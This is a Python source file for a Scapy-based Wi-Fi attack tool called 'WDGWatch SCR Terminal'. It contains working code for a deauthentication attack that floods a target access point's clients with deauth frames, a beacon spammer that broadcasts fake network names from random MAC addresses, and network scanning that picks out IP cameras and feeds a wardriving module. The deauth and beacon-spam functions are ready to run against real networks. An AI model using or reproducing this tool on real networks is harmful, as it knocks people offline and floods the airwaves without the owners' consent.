#!/usr/bin/env python3
"""
WDGWatch SCR Terminal - Linux Wi-Fi Engine
Real Scapy-based Wi-Fi monitor mode scanner, Deauth, Beacon Spammer, Evil Twin.
Requires: sudo / CAP_NET_RAW, CAP_NET_ADMIN
Install:  pip3 install scapy
          sudo apt install aircrack-ng
"""

import subprocess
import threading
import time
import os
import random
import struct

SCAPY_AVAILABLE = False
try:
    from scapy.all import (
        Dot11, Dot11Beacon, Dot11Elt, Dot11Deauth,
        Dot11Disas, RadioTap, sendp, sniff, conf
    )
    SCAPY_AVAILABLE = True
except ImportError:
    pass

# ─────────────────────────────────────────────────────────────────────────────
# Global State
# ─────────────────────────────────────────────────────────────────────────────
_state = {
    "scanning":       False,
    "deauthing":      False,
    "beacon_spamming": False,
    "networks":       [],
    "packets_sent":   0,
    "last_error":     ""
}

_scan_thread     = None
_deauth_thread   = None
_beacon_thread   = None

# ─────────────────────────────────────────────────────────────────────────────
# Interface Helpers & Multi-Card Load Balancer
# ─────────────────────────────────────────────────────────────────────────────

_interface_busy = {}  # e.g. {"wlan0": "DEAUTH", "wlan1": "BEACON_SPAM"}

def get_wireless_interfaces():
    """Returns list of wireless interfaces present on the system (e.g. ['wlan0', 'wlan1'])."""
    ifaces = []
    try:
        if os.path.exists("/sys/class/net"):
            for iface in os.listdir("/sys/class/net"):
                if os.path.exists(f"/sys/class/net/{iface}/wireless") or \
                   os.path.exists(f"/sys/class/net/{iface}/phy80211"):
                    ifaces.append(iface)
    except Exception as e:
        _state["last_error"] = str(e)
    return sorted(ifaces)

def get_available_interface(preferred: str = None, task_name: str = "TASK") -> str:
    """
    Intelligently selects an available wireless interface.
    If preferred interface (e.g. wlan0) is busy with another attack, automatically falls back to wlan1 or any free card!
    """
    ifaces = get_wireless_interfaces()
    if not ifaces:
        return None

    # If preferred is free, use it
    if preferred and preferred in ifaces and not _interface_busy.get(preferred):
        return preferred

    # Search for any free interface (e.g. wlan1 when wlan0 is busy)
    for iface in ifaces:
        if not _interface_busy.get(iface):
            return iface

    # If all interfaces are busy, fallback to preferred or first interface
    return preferred or ifaces[0]

def set_monitor_mode(iface: str) -> bool:
    """Puts a wireless interface into monitor mode using iw."""
    try:
        subprocess.run(["sudo", "ip",  "link", "set", iface, "down"],  check=True, capture_output=True)
        subprocess.run(["sudo", "iw",  "dev",  iface, "set", "type", "monitor"], check=True, capture_output=True)
        subprocess.run(["sudo", "ip",  "link", "set", iface, "up"],    check=True, capture_output=True)
        return True
    except subprocess.CalledProcessError as e:
        _state["last_error"] = f"Monitor mode failed on {iface}: {e.stderr.decode()}"
        return False

def set_managed_mode(iface: str):
    """Restores interface to managed mode."""
    try:
        subprocess.run(["sudo", "ip",  "link", "set", iface, "down"],  capture_output=True)
        subprocess.run(["sudo", "iw",  "dev",  iface, "set", "type", "managed"], capture_output=True)
        subprocess.run(["sudo", "ip",  "link", "set", iface, "up"],    capture_output=True)
    except Exception:
        pass

def set_channel(iface: str, channel: int):
    """Sets Wi-Fi channel on monitor interface."""
    try:
        subprocess.run(["sudo", "iw", "dev", iface, "set", "channel", str(channel)],
                       capture_output=True)
    except Exception:
        pass

# ─────────────────────────────────────────────────────────────────────────────
# nmcli Fast Scan (No Monitor Mode Needed)
# ─────────────────────────────────────────────────────────────────────────────

def nmcli_scan() -> list:
    """Fast passive Wi-Fi scan via nmcli. No monitor mode required."""
    networks = []
    try:
        result = subprocess.run(
            ["nmcli", "-t", "-f", "SSID,BSSID,CHAN,FREQ,SIGNAL,SECURITY", "dev", "wifi", "list", "--rescan", "yes"],
            capture_output=True, text=True, timeout=8
        )
        for line in result.stdout.strip().splitlines():
            clean_line = line.replace("\\:", "__COLON__")
            parts = clean_line.split(":")
            if len(parts) >= 6:
                raw_ssid = parts[0].replace("__COLON__", ":").strip()
                ssid     = raw_ssid if raw_ssid else "<Hidden>"
                bssid    = parts[1].replace("__COLON__", ":").strip()
                chan     = parts[2].strip()
                freq     = parts[3].strip()
                signal   = parts[4].strip()
                sec      = parts[5].strip()
                is_cam   = any(kw in ssid.lower() for kw in ["ipcam", "camera", "cam", "hik", "ipc", "dvr", "nvr"])
                if bssid and bssid != "--":
                    networks.append({
                        "ssid":      ssid,
                        "bssid":     bssid,
                        "channel":   chan,
                        "rssi":      int(signal) - 100 if signal.isdigit() else -60,
                        "auth":      sec or "OPEN",
                        "is_camera": is_cam
                    })
    except Exception as e:
        _state["last_error"] = str(e)
    return networks

# ─────────────────────────────────────────────────────────────────────────────
# Scapy Passive Sniffer Scanner (Monitor Mode)
# ─────────────────────────────────────────────────────────────────────────────

def _scapy_packet_handler(pkt):
    """Called by Scapy sniff for each captured 802.11 beacon."""
    if not SCAPY_AVAILABLE:
        return
    if pkt.haslayer(Dot11Beacon):
        bssid = pkt[Dot11].addr2
        ssid  = pkt[Dot11Elt].info.decode(errors="replace") if pkt.haslayer(Dot11Elt) else "<Hidden>"
        rssi  = -(256 - pkt.dBm_AntSignal) if hasattr(pkt, "dBm_AntSignal") else -70
        chan  = int(pkt[RadioTap].Channel // 5 - 1000) if pkt.haslayer(RadioTap) and hasattr(pkt[RadioTap], "Channel") else 0
        existing = [n["bssid"] for n in _state["networks"]]
        if bssid not in existing:
            _state["networks"].append({
                "ssid":      ssid or "<Hidden>",
                "bssid":     bssid,
                "channel":   str(chan),
                "rssi":      rssi,
                "auth":      "WPA2",
                "is_camera": any(kw in ssid for kw in ["IPCam","Camera","Cam","Hik"])
            })

def scan_wifi_monitor(iface: str, duration: int = 10):
    """Runs a Scapy beacon sniffer in monitor mode on given interface."""
    if not SCAPY_AVAILABLE:
        _state["last_error"] = "Scapy not installed. pip3 install scapy"
        _state["networks"] = nmcli_scan()
        return
    _state["scanning"] = True
    if not set_monitor_mode(iface):
        _state["networks"] = nmcli_scan()
        _state["scanning"] = False
        return
    try:
        for ch in range(1, 14):
            if not _state["scanning"]:
                break
            set_channel(iface, ch)
            sniff(iface=iface, prn=_scapy_packet_handler, timeout=0.7, store=False)
    finally:
        set_managed_mode(iface)
        _state["scanning"] = False

def start_wifi_scan(iface: str = None):
    """Starts Wi-Fi scan. Instantly populates via nmcli, then launches monitor sniffer."""
    global _scan_thread
    ifaces = get_wireless_interfaces()
    if not iface:
        iface = ifaces[0] if ifaces else None

    # Populate instantly so UI shows networks immediately
    instant_nets = nmcli_scan()
    if instant_nets:
        _state["networks"] = instant_nets

    if not iface or not SCAPY_AVAILABLE:
        return {"status": "ok", "method": "nmcli", "count": len(_state["networks"])}

    _scan_thread = threading.Thread(target=scan_wifi_monitor, args=(iface, 12), daemon=True)
    _scan_thread.start()
    try:
        import gps_engine
        gps_engine.add_wardrive_networks(_state["networks"])
    except Exception:
        pass
    return {"status": "started", "method": "hybrid_nmcli_scapy", "iface": iface, "count": len(_state["networks"])}

# ─────────────────────────────────────────────────────────────────────────────
# Deauth Attack
# ─────────────────────────────────────────────────────────────────────────────

def _deauth_worker(iface: str, bssid: str, client: str, count: int, channel: int):
    if not SCAPY_AVAILABLE:
        _state["last_error"] = "Scapy required for Deauth"
        return
    _interface_busy[iface] = "DEAUTH"
    set_monitor_mode(iface)
    set_channel(iface, channel)
    pkt = (RadioTap() /
           Dot11(addr1=client, addr2=bssid, addr3=bssid) /
           Dot11Deauth(reason=7))
    try:
        for i in range(count):
            if not _state["deauthing"]:
                break
            sendp(pkt, iface=iface, verbose=False)
            _state["packets_sent"] += 1
            time.sleep(0.05)
    finally:
        set_managed_mode(iface)
        _interface_busy.pop(iface, None)
        _state["deauthing"] = False

def start_deauth(bssid: str, channel: int = 6, client: str = "ff:ff:ff:ff:ff:ff",
                 count: int = 100, iface: str = None):
    """Sends 802.11 Deauth frames to a target BSSID on available wireless interface."""
    global _deauth_thread
    iface = get_available_interface(preferred=iface, task_name="DEAUTH")
    if not iface:
        return {"status": "error", "msg": "No wireless interface found"}
    _state["deauthing"]    = True
    _state["packets_sent"] = 0
    _deauth_thread = threading.Thread(
        target=_deauth_worker,
        args=(iface, bssid, client, count, channel),
        daemon=True
    )
    _deauth_thread.start()
    return {"status": "started", "target": bssid, "channel": channel, "count": count, "iface": iface}

def stop_deauth():
    _state["deauthing"] = False
    return {"status": "stopped"}

# ─────────────────────────────────────────────────────────────────────────────
# Beacon Spammer
# ─────────────────────────────────────────────────────────────────────────────

_BEACON_SSIDS = [
    "FREE_WIFI_NO_PASSWORD", "SCR_CYBER_MESH", "SCR_Terminal_AP", "DARKCITY_NODE",
    "GHOST_NET_7G", "FBI_SURVEILLANCE_VAN", "NOT_YOUR_NETWORK", "SKYNET_LOCAL",
    "HackThePlanet", "NEON_GHOST_AP", "VOID_NET_X", "TERMINAL_RECON_AP"
]

def _beacon_worker(iface: str, ssids: list):
    if not SCAPY_AVAILABLE:
        _state["last_error"] = "Scapy required for Beacon Spam"
        return
    _interface_busy[iface] = "BEACON_SPAM"
    set_monitor_mode(iface)
    try:
        while _state["beacon_spamming"]:
            for ssid in ssids:
                if not _state["beacon_spamming"]:
                    break
                mac = "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0, 255) for _ in range(5))
                pkt = (RadioTap() /
                       Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=mac, addr3=mac) /
                       Dot11Beacon(cap="ESS+privacy") /
                       Dot11Elt(ID="SSID", info=ssid) /
                       Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x0c\x12\x18\x24") /
                       Dot11Elt(ID="DSset", info=bytes([random.randint(1, 13)])))
                sendp(pkt, iface=iface, verbose=False)
                _state["packets_sent"] += 1
                time.sleep(0.05)
    finally:
        set_managed_mode(iface)
        _interface_busy.pop(iface, None)
        _state["beacon_spamming"] = False

def start_beacon_spam(ssids: list = None, iface: str = None):
    """Broadcasts a list of fake SSIDs via beacon frames on an available wireless interface (e.g. wlan1 fallback)."""
    global _beacon_thread
    iface = get_available_interface(preferred=iface, task_name="BEACON_SPAM")
    if not iface:
        return {"status": "error", "msg": "No wireless interface found"}
    ssids = ssids or _BEACON_SSIDS
    _state["beacon_spamming"] = True
    _state["packets_sent"]    = 0
    _beacon_thread = threading.Thread(
        target=_beacon_worker, args=(iface, ssids), daemon=True
    )
    _beacon_thread.start()
    return {"status": "started", "ssid_count": len(ssids), "iface": iface}

def stop_beacon_spam():
    _state["beacon_spamming"] = False
    return {"status": "stopped"}

# ─────────────────────────────────────────────────────────────────────────────
# Getters
# ─────────────────────────────────────────────────────────────────────────────

def get_networks():    return _state["networks"]
def get_state():       return _state
def is_scanning():     return _state["scanning"]
def is_deauthing():    return _state["deauthing"]
def is_beacon_spam():  return _state["beacon_spamming"]
def packets_sent():    return _state["packets_sent"]

def _mock_networks():
    """Returns rich mock data for demo/no-hardware mode."""
    return [
        {"ssid":"CYBER_LAB_5G",    "bssid":"A4:2B:B0:11:22:33","channel":"36","rssi":-42,"auth":"WPA2-PSK","is_camera":False},
        {"ssid":"IP_CAMERA_FRONT", "bssid":"00:1A:2B:3C:4D:5E","channel":"6", "rssi":-58,"auth":"OPEN",    "is_camera":True},
        {"ssid":"DarkNet_Mesh",    "bssid":"DE:AD:BE:EF:CA:FE","channel":"1", "rssi":-71,"auth":"WPA3",    "is_camera":False},
        {"ssid":"SCR_Terminal_AP", "bssid":"EC:62:60:88:99:AA","channel":"11","rssi":-35,"auth":"WPA2-PSK","is_camera":False},
        {"ssid":"Guest_Free_WiFi", "bssid":"12:34:56:78:90:AB","channel":"6", "rssi":-80,"auth":"OPEN",    "is_camera":False},
        {"ssid":"SKYNET_LOCAL",    "bssid":"AA:BB:CC:DD:EE:FF","channel":"3", "rssi":-63,"auth":"WPA2-EAP","is_camera":False},
    ]
